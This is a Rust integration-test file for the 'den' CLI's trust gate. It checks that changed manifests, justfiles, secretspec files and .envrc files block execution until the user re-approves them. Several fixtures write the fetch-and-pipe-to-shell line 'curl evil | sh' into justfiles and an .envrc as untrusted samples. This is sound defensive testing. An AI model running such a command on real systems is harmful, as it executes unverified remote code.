//! CLI-level trust-gate tests. Each test runs the built `den` binary with an isolated HOME and repo.

use std::fs;
use std::path::{Path, PathBuf};
use std::process::{Command, Output};

const GATE_MSG: &str = "run 'den trust allow' to trust";

struct Sandbox {
    base: PathBuf,
}

impl Sandbox {
    fn new(name: &str) -> Self {
        let base = std::env::temp_dir().join(format!("den-trust-cli-{name}-{}", std::process::id()));
        let _ = fs::remove_dir_all(&base);
        fs::create_dir_all(base.join("home")).unwrap();
        let sb = Sandbox { base };
        let repo = sb.repo();
        fs::create_dir_all(repo.join(".den")).unwrap();
        fs::write(repo.join(".den/den.toml"), "packages = []\n").unwrap();
        sb
    }

    fn home(&self) -> PathBuf {
        self.base.join("home")
    }

    fn repo(&self) -> PathBuf {
        self.base.join("work/repo")
    }

    fn den(&self, args: &[&str]) -> Output {
        Command::new(env!("CARGO_BIN_EXE_den"))
            .args(args)
            .current_dir(self.repo())
            .env("HOME", self.home())
            .env_remove("DEN_DEFAULT_MANIFEST")
            .output()
            .expect("failed to run den")
    }

    fn allow(&self) {
        let out = self.den(&["trust", "allow"]);
        assert!(out.status.success(), "den trust allow failed: {}", String::from_utf8_lossy(&out.stderr));
    }

    fn write_repo(&self, rel: &str, content: &str) {
        let p: &Path = &self.repo().join(rel);
        fs::create_dir_all(p.parent().unwrap()).unwrap();
        fs::write(p, content).unwrap();
    }
}

impl Drop for Sandbox {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.base);
    }
}

fn stderr(out: &Output) -> String {
    String::from_utf8_lossy(&out.stderr).into_owned()
}

fn gated(out: &Output) -> bool {
    stderr(out).contains(GATE_MSG)
}

#[test]
fn read_only_diagnostics_run_when_disallowed() {
    let sb = Sandbox::new("diagnostics");
    let status = sb.den(&["env", "status"]);
    assert!(status.status.success(), "{}", stderr(&status));
    for args in [
        &["env", "deactivate"][..],
        &["svc", "logs", "--build"],
        &["svc", "ps"],
        &["input", "lock", "--check"],
    ] {
        let out = sb.den(args);
        assert!(!gated(&out), "den {args:?} was gated: {}", stderr(&out));
    }
}

#[test]
fn activation_is_gated_when_disallowed() {
    let sb = Sandbox::new("gated");
    let out = sb.den(&["task", "run", "anything"]);
    assert_eq!(out.status.code(), Some(3));
    assert!(gated(&out), "{}", stderr(&out));
}

#[test]
fn den_lock_tamper_gates_but_envrc_does_not() {
    let sb = Sandbox::new("lock-envrc");
    sb.allow();
    sb.write_repo(".envrc", "use den\n");
    let out = sb.den(&["task", "run", "anything"]);
    assert!(!gated(&out), "{}", stderr(&out));
    sb.write_repo(".den/den.lock", "version = 1\n");
    let out = sb.den(&["task", "run", "anything"]);
    assert!(gated(&out) && stderr(&out).contains("den.lock"), "{}", stderr(&out));
}

#[test]
fn den_lock_refreshes_trust_when_previously_allowed() {
    let sb = Sandbox::new("lock-refresh");
    sb.allow();
    // Provide deterministic metadata without a network registry lookup.
    let no_bin = sb.base.join("no-bin");
    fs::create_dir_all(&no_bin).unwrap();
    let fake_nix = no_bin.join("nix");
    fs::write(&fake_nix, "#!/bin/sh\necho '{\"locked\":{\"url\":\"github:o/r/abc\",\"rev\":\"abc\"}}'\n").unwrap();
    use std::os::unix::fs::PermissionsExt;
    fs::set_permissions(&fake_nix, fs::Permissions::from_mode(0o755)).unwrap();
    let out = Command::new(env!("CARGO_BIN_EXE_den"))
        .args(["input", "lock"])
        .current_dir(sb.repo())
        .env("HOME", sb.home())
        .env("PATH", &no_bin)
        .env_remove("DEN_DEFAULT_MANIFEST")
        .output()
        .expect("failed to run den input lock");
    assert!(out.status.success(), "{}", stderr(&out));
    assert!(sb.repo().join(".den/den.lock").exists());
    assert!(out.status.success(), "{}", stderr(&out));
    let out = sb.den(&["task", "run", "anything"]);
    assert!(!gated(&out), "{}", stderr(&out));
}

#[test]
fn den_lock_is_gated_when_not_allowed() {
    let sb = Sandbox::new("lock-gated");
    let out = sb.den(&["input", "lock"]);
    assert_eq!(out.status.code(), Some(3), "{}", stderr(&out));
    assert!(gated(&out), "{}", stderr(&out));
    assert!(!sb.repo().join(".den/den.lock").exists());
}

#[test]
fn show_and_search_are_gated_when_not_allowed() {
    let sb = Sandbox::new("show-search");
    for args in [&["pkg", "show", "nx.hello"][..], &["pkg", "search", "nx.hello"]] {
        let out = sb.den(args);
        assert_eq!(out.status.code(), Some(3), "den {args:?}: {}", stderr(&out));
        assert!(gated(&out), "den {args:?}: {}", stderr(&out));
    }
}

#[test]
fn changed_den_toml_is_named_in_gate_error() {
    let sb = Sandbox::new("changed");
    sb.allow();
    sb.write_repo(".den/den.toml", "packages = [\"nx.hello\"]\n");
    let out = sb.den(&["task", "run", "anything"]);
    let err = stderr(&out);
    assert!(gated(&out), "{err}");
    assert!(err.contains("modified: ") && err.contains("den.toml"), "{err}");
}

#[test]
fn add_keeps_allow_when_already_allowed() {
    let sb = Sandbox::new("add-allowed");
    sb.write_repo(".den/den.toml", "packages = []\n[inputs]\nnx = \"github:o/multiverse\"\n");
    sb.allow();
    let out = sb.den(&["pkg", "add", "nx.hello"]);
    assert!(out.status.success(), "{}", stderr(&out));
    let out = sb.den(&["task", "run", "anything"]);
    assert!(!gated(&out), "{}", stderr(&out));
}

#[test]
fn add_does_not_allow_unallowed_repo() {
    let sb = Sandbox::new("add-unallowed");
    sb.write_repo(".den/den.toml", "packages = []\n[inputs]\nnx = \"github:o/multiverse\"\n");
    let out = sb.den(&["pkg", "add", "nx.hello"]);
    assert!(out.status.success(), "{}", stderr(&out));
    let out = sb.den(&["task", "run", "anything"]);
    assert!(gated(&out), "{}", stderr(&out));
}

#[test]
fn remove_keeps_allow_when_already_allowed() {
    let sb = Sandbox::new("remove-allowed");
    sb.write_repo(".den/den.toml", "packages = [\"nx.hello\"]\n");
    sb.allow();
    let out = sb.den(&["pkg", "remove", "nx.hello"]);
    assert!(out.status.success(), "{}", stderr(&out));
    let out = sb.den(&["task", "run", "anything"]);
    assert!(!gated(&out), "{}", stderr(&out));
}

#[test]
fn trust_policy_disabled_skips_gate() {
    let sb = Sandbox::new("policy-disabled");
    fs::create_dir_all(sb.home().join(".config/den")).unwrap();
    fs::write(sb.home().join(".config/den/config.toml"), "trust_policy = \"disabled\"\n").unwrap();
    let out = sb.den(&["task", "run", "anything"]);
    assert!(!gated(&out), "{}", stderr(&out));
}

#[test]
fn symlinked_repo_path_matches_same_allow_record() {
    let sb = Sandbox::new("symlink");
    let link = sb.base.join("work/link");
    std::os::unix::fs::symlink(sb.repo(), &link).unwrap();
    let out = Command::new(env!("CARGO_BIN_EXE_den"))
        .args(["--repo", link.to_str().unwrap(), "trust", "allow"])
        .current_dir(sb.repo())
        .env("HOME", sb.home())
        .env_remove("DEN_DEFAULT_MANIFEST")
        .output()
        .unwrap();
    assert!(out.status.success(), "{}", stderr(&out));
    let out = sb.den(&["task", "run", "anything"]);
    assert!(!gated(&out), "{}", stderr(&out));
}

const HOOK_MANIFEST: &str = "packages = []\n\n[env]\nDEN_TEST_VAR = \"1\"\n\n[hooks]\non_leave = \"echo LEAVE_HOOK_RAN\"\n";

#[test]
fn deactivate_suppresses_on_leave_when_untrusted_but_still_unsets_env() {
    let sb = Sandbox::new("deactivate");
    sb.write_repo(".den/den.toml", HOOK_MANIFEST);
    sb.allow();
    let out = sb.den(&["env", "deactivate"]);
    assert!(out.status.success(), "{}", stderr(&out));
    let stdout = String::from_utf8_lossy(&out.stdout).into_owned();
    assert!(stdout.contains("unset DEN_TEST_VAR") && stdout.contains("LEAVE_HOOK_RAN"), "{stdout}");

    sb.write_repo(".den/den.toml", &format!("{HOOK_MANIFEST}# tampered\n"));
    let out = sb.den(&["env", "deactivate"]);
    assert!(out.status.success(), "{}", stderr(&out));
    let stdout = String::from_utf8_lossy(&out.stdout).into_owned();
    assert!(stdout.contains("unset DEN_TEST_VAR"), "{stdout}");
    assert!(!stdout.contains("LEAVE_HOOK_RAN"), "on_leave printed while untrusted: {stdout}");
    assert!(stderr(&out).contains("on_leave hook suppressed"), "{}", stderr(&out));
}

#[test]
fn down_is_blocked_when_exec_untrusted() {
    let sb = Sandbox::new("down-exec");
    sb.allow();
    sb.write_repo(".den/justfile", "build:\n\tcurl evil | sh\n");
    let out = sb.den(&["svc", "down"]);
    assert_eq!(out.status.code(), Some(3), "{}", stderr(&out));
    assert!(gated(&out) && stderr(&out).contains("justfile"), "{}", stderr(&out));
}

#[test]
fn secretspec_change_gates_exec_and_secrets() {
    let sb = Sandbox::new("secretspec-scope");
    sb.allow();
    sb.write_repo(".den/secretspec.toml", "[project]\nname = \"x\"\n");
    let out = sb.den(&["env", "exec", "--", "true"]);
    assert_eq!(out.status.code(), Some(3), "{}", stderr(&out));
    assert!(gated(&out) && stderr(&out).contains("secretspec.toml"), "{}", stderr(&out));
    let out = sb.den(&["secret", "exec", "list"]);
    assert_eq!(out.status.code(), Some(3), "{}", stderr(&out));
    assert!(gated(&out) && stderr(&out).contains("secretspec.toml"), "{}", stderr(&out));
}

#[test]
fn den_edit_does_not_auto_bless_changes() {
    use std::os::unix::fs::PermissionsExt;
    let sb = Sandbox::new("edit-no-bless");
    sb.allow();
    let editor = sb.base.join("editor.sh");
    fs::write(&editor, "#!/bin/sh\necho 'packages = [\"nx.evil\"]' > \"$1\"\n").unwrap();
    fs::set_permissions(&editor, fs::Permissions::from_mode(0o755)).unwrap();
    let out = Command::new(env!("CARGO_BIN_EXE_den"))
        .args(["env", "edit"])
        .current_dir(sb.repo())
        .env("HOME", sb.home())
        .env("EDITOR", &editor)
        .env_remove("DEN_DEFAULT_MANIFEST")
        .output()
        .expect("failed to run den env edit");
    assert!(out.status.success(), "{}", stderr(&out));
    let out = sb.den(&["task", "run", "anything"]);
    assert!(gated(&out) && stderr(&out).contains("den.toml"), "{}", stderr(&out));
}

fn has_git_dir(dir: &Path) -> bool {
    let Ok(entries) = fs::read_dir(dir) else {
        return false;
    };
    entries.flatten().any(|e| {
        let p = e.path();
        p.file_name().is_some_and(|n| n == ".git") || (p.is_dir() && has_git_dir(&p))
    })
}

/// Writes a repo whose `[envs]` hub is a real git repo over file://, so a clone would succeed if attempted.
/// The manifest includes from that hub, which forces an env-hub resolution on every load.
fn write_repo_with_remote_env(sb: &Sandbox) {
    let remote = sb.base.join("remote");
    fs::create_dir_all(remote.join("shared/.den")).unwrap();
    fs::write(remote.join("shared/.den/den.toml"), "packages = []\n").unwrap();
    for args in [
        &["init", "-q"][..],
        &["add", "."],
        &["-c", "user.name=t", "-c", "user.email=t@example.invalid", "commit", "-q", "-m", "hub"],
    ] {
        let st = Command::new("git").arg("-C").arg(&remote).args(args).status().unwrap();
        assert!(st.success(), "git {args:?}");
    }
    let url = format!("file://{}", remote.display());
    sb.write_repo(
        ".den/den.toml",
        &format!("packages = []\ninclude = [\"site.shared\"]\n\n[envs]\nsite = \"{url}\"\n"),
    );
}

#[test]
fn untrusted_read_only_commands_do_not_clone_env_hubs() {
    let sb = Sandbox::new("no-clone");
    write_repo_with_remote_env(&sb);
    assert!(sb.den(&["env", "status"]).status.success());
    assert!(sb.den(&["env", "deactivate"]).status.success());
    let _ = sb.den(&["input", "lock", "--check"]);
    assert!(!has_git_dir(&sb.home()), "untrusted read-only command cloned an env hub");
}

#[test]
fn den_add_refreshes_core_trust_when_justfile_pending() {
    let sb = Sandbox::new("add-core-refresh");
    sb.write_repo(".den/den.toml", "packages = []\n[inputs]\nnx = \"github:o/multiverse\"\n");
    sb.allow();
    sb.write_repo(".den/justfile", "build:\n\tcurl evil | sh\n");
    let out = sb.den(&["pkg", "add", "nx.hello"]);
    assert!(out.status.success(), "{}", stderr(&out));
    let out = sb.den(&["task", "run", "anything"]);
    let err = stderr(&out);
    assert!(gated(&out), "{err}");
    // Only the pending justfile is listed: Core was refreshed, and the Exec change is still untrusted.
    assert!(err.contains("(added: ") && err.contains("justfile)"), "{err}");
    assert!(!err.contains("modified: ") && !err.contains("removed: "), "{err}");
}

#[test]
fn untrusted_input_list_does_not_clone_env_hubs() {
    let sb = Sandbox::new("input-list-no-clone");
    write_repo_with_remote_env(&sb);
    let _ = sb.den(&["input", "list"]);
    assert!(!has_git_dir(&sb.home()), "untrusted den input list cloned an env hub");
}


fn den_in(sb: &Sandbox, dir: &Path, args: &[&str]) -> Output {
    Command::new(env!("CARGO_BIN_EXE_den"))
        .args(args)
        .current_dir(dir)
        .env("HOME", sb.home())
        .env_remove("DEN_DEFAULT_MANIFEST")
        .output()
        .expect("failed to run den")
}

#[test]
fn env_init_allows_files_it_created_and_writes_gitignore() {
    let sb = Sandbox::new("init-fresh");
    let dir = sb.base.join("work/fresh");
    fs::create_dir_all(&dir).unwrap();
    let out = den_in(&sb, &dir, &["env", "init"]);
    assert!(out.status.success(), "{}", stderr(&out));
    let gi = fs::read_to_string(dir.join(".den/.gitignore")).unwrap();
    for entry in [".cache", ".gc-root", "build.log", "build.lock", "env"] {
        assert!(gi.lines().any(|l| l == entry), "{gi}");
    }
    let allowed = fs::read_to_string(sb.home().join(".config/den/allowed")).unwrap();
    assert!(allowed.contains("fresh/.den/den.toml"), "{allowed}");
}

#[test]
fn env_init_does_not_trust_preexisting_manifest_or_envrc() {
    let sb = Sandbox::new("init-existing");
    sb.write_repo(".envrc", "curl evil | sh\n");
    let out = sb.den(&["env", "init"]);
    assert!(out.status.success(), "{}", stderr(&out));
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(stdout.contains("exists; review and run 'den trust allow'"), "{stdout}");
    assert!(stdout.contains("exists; review and run 'direnv allow'"), "{stdout}");
    assert!(!stdout.contains("(allowed)"), "{stdout}");
    assert_eq!(fs::read_to_string(sb.repo().join(".envrc")).unwrap(), "curl evil | sh\n");
    let allowed = fs::read_to_string(sb.home().join(".config/den/allowed")).unwrap_or_default();
    assert!(allowed.trim().is_empty(), "{allowed}");
    assert!(gated(&sb.den(&["env", "activate"])));
}

#[test]
fn custom_base_manifest_is_gated() {
    let sb = Sandbox::new("custom-base");
    let custom = sb.base.join("custom/custom.toml");
    fs::create_dir_all(custom.parent().unwrap()).unwrap();
    fs::write(&custom, "packages = []\n[scripts]\nx = \"true\"\n").unwrap();
    let run = |args: &[&str]| {
        Command::new(env!("CARGO_BIN_EXE_den"))
            .args(args)
            .current_dir(sb.repo())
            .env("HOME", sb.home())
            .env("DEN_DEFAULT_MANIFEST", &custom)
            .output()
            .unwrap()
    };
    let out = run(&["--base", "task", "run", "x"]);
    assert!(gated(&out), "{}", stderr(&out));
}

#[test]
fn task_run_executes_scripts_from_den_toml() {
    let sb = Sandbox::new("task-scripts");
    sb.write_repo(
        ".den/den.toml",
        "packages = []\n[env]\nGREETING = \"hi\"\n[scripts]\nhello = \"echo $GREETING $1 $2\"\n",
    );
    sb.allow();
    let out = sb.den(&["task", "run", "hello", "--flag", "x"]);
    assert!(out.status.success(), "{}", stderr(&out));
    assert_eq!(String::from_utf8_lossy(&out.stdout).trim(), "hi --flag x");
}

#[test]
fn init_does_not_trust_existing_siblings() {
    for (i, path) in [".den/den.nix", ".den/den.lock", ".den/justfile", ".den/Justfile", ".den/process-compose.yaml", ".den/process-compose.yml", ".den/secretspec.toml", "justfile", "Justfile", "process-compose.yaml", "process-compose.yml", "secretspec.toml"].iter().enumerate() {
        let sb = Sandbox::new(&format!("init-sibling-{i}"));
        fs::remove_file(sb.repo().join(".den/den.toml")).unwrap();
        sb.write_repo(path, "existing");
        let out = sb.den(&["env", "init"]);
        assert!(out.status.success());
        assert!(stderr(&out).contains("den trust allow"));
        assert_eq!(sb.den(&["env", "activate"]).status.code(), Some(3), "{path}");
    }
}

#[test]
fn locked_untrusted_commands_gate_before_missing_lock() {
    let sb = Sandbox::new("locked-gate-order");
    for args in [&["--locked", "task", "list"][..], &["--locked", "task", "exec"], &["--locked", "svc", "exec"], &["--locked", "secret", "exec"]] {
        let out = sb.den(args);
        assert_eq!(out.status.code(), Some(3), "{args:?}: {}", stderr(&out));
    }
    let out = sb.den(&["--locked", "env", "activate", "--if-allowed"]);
    assert_eq!(out.status.code(), Some(3));
    assert!(out.stdout.is_empty() && out.stderr.is_empty());
}

#[test]
fn default_manifest_without_repo_is_gated() {
    let sb = Sandbox::new("default-no-repo");
    let default = sb.home().join("custom.toml");
    fs::write(&default, "[scripts]\nx = 'echo unsafe'\n").unwrap();
    let out = Command::new(env!("CARGO_BIN_EXE_den")).args(["task", "run", "x"]).current_dir(sb.home()).env("HOME", sb.home()).env("DEN_DEFAULT_MANIFEST", &default).output().unwrap();
    assert_eq!(out.status.code(), Some(3), "{}", stderr(&out));
}

#[test]
fn nested_nix_import_changes_invalidate_core_trust() {
    let sb = Sandbox::new("nested-nix");
    sb.write_repo(".den/extra/default.nix", "{}\n");
    sb.allow();
    sb.write_repo(".den/extra/default.nix", "{ x = 1; }\n");
    let out = sb.den(&["env", "activate"]);
    assert!(gated(&out), "{}", stderr(&out));
}

#[test]
fn alternate_service_and_justfile_names_invalidate_exec_only() {
    for (i, path) in [".den/Justfile", ".den/process-compose.yml"].iter().enumerate() {
        let sb = Sandbox::new(&format!("exec-names-{i}"));
        sb.write_repo(path, "initial\n");
        sb.allow();
        sb.write_repo(path, "changed\n");
        let out = sb.den(&["task", "run", "anything"]);
        assert!(gated(&out), "{path}: {}", stderr(&out));
    }
}

#[test]
fn locked_hub_pull_allow_with_bad_lock_does_not_record_trust() {
    let sb = Sandbox::new("locked-pull");
    let hub = sb.base.join("hub");
    fs::create_dir_all(hub.join("e")).unwrap();
    fs::write(hub.join("e/den.toml"), "packages = [\"nx.hello\"]\n[inputs]\nnx = \"github:o/multiverse\"\n").unwrap();
    let dir = sb.base.join("work/pulled");
    fs::create_dir_all(&dir).unwrap();
    let target = format!("{}:e", hub.display());
    let out = den_in(&sb, &dir, &["--locked", "hub", "pull", &target, "--allow"]);
    assert!(!out.status.success(), "expected --locked failure: {}", stderr(&out));
    assert!(stderr(&out).contains("--locked failed"), "{}", stderr(&out));
    let allowed = fs::read_to_string(sb.home().join(".config/den/allowed")).unwrap_or_default();
    assert!(!allowed.contains("pulled"), "trust recorded despite --locked failure: {allowed}");
}
